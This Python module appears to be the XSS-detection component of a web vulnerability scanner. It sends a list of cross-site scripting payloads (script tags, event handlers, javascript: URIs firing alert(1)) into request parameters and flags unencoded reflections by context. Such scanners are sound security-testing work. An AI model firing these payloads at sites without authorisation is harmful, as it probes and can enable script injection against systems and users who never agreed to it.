import re
from loguru import logger as log

PAYLOADS = [
    "<script>alert(1)</script>",
    "\"><script>alert(1)</script>",
    "';alert(1);//",
    "<img src=x onerror=alert(1)>",
    "\"><img src=x onerror=alert(1)>",
    "<svg onload=alert(1)>",
    "javascript:alert(1)",
    "<body onload=alert(1)>",
    "<iframe src=javascript:alert(1)>",
    "'';!--\"<XSS>=&{()}",
    "<details open ontoggle=alert(1)>",
    "\" autofocus onfocus=alert(1) x=\"",
    "<input autofocus onfocus=alert(1)>",
    "<marquee onstart=alert(1)>",
    "<a href=\"javascript:alert(1)\">click</a>",
]

ENCODED_MARKERS = ["&lt;", "&gt;", "&quot;", "&#39;", "&#x27;"]


class XssDetector:
    def __init__(self, requester, cfg):
        self.req = requester
        self.cfg = cfg

    async def _send(self, method, url, param, payload, params):
        p = dict(params)
        p[param] = payload
        if method == "GET":
            return await self.req.request("GET", url, params=p)
        return await self.req.request(method, url, data=p)

    def _is_reflected(self, payload: str, text: str) -> bool:
        return payload in text

    def _is_encoded(self, payload: str, text: str) -> bool:
        core = payload.replace("<", "").replace(">", "")
        return any(m in text for m in ENCODED_MARKERS) and core in text

    def _context(self, payload: str, text: str) -> str:
        """Determine reflection context from surrounding markup (excluding the payload itself)."""
        idx = text.find(payload)
        if idx == -1:
            return "unknown"
        before = text[max(0, idx - 120):idx].lower()

        # Inside an unclosed HTML comment
        last_comment_open = before.rfind("<!--")
        last_comment_close = before.rfind("-->")
        if last_comment_open > last_comment_close:
            return "html-comment"

        # Inside an unclosed <script> block
        last_script_open = before.rfind("<script")
        last_script_close = before.rfind("</script")
        if last_script_open > last_script_close:
            return "script"

        # Inside an open HTML tag attribute value
        last_lt = before.rfind("<")
        last_gt = before.rfind(">")
        if last_lt > last_gt:
            tag_fragment = before[last_lt:]
            if re.search(r'=\s*["\'][^"\']*$', tag_fragment):
                return "attribute"

        return "html-body"

    async def scan(self, method, url, param, params) -> list:
        findings = []
        for payload in PAYLOADS:
            r = await self._send(method, url, param, payload, params)
            if not r:
                continue
            if self._is_reflected(payload, r["text"]):
                ctx = self._context(payload, r["text"])
                findings.append({
                    "param": param,
                    "type": "xss",
                    "payload": payload,
                    "context": ctx,
                    "url": url,
                    "method": method,
                })
                log.success(f"[xss] param={param} payload={payload[:40]} context={ctx}")
                break
            if self._is_encoded(payload, r["text"]):
                log.debug(f"[xss] encoded (safe) param={param} payload={payload[:30]}")
        return findings
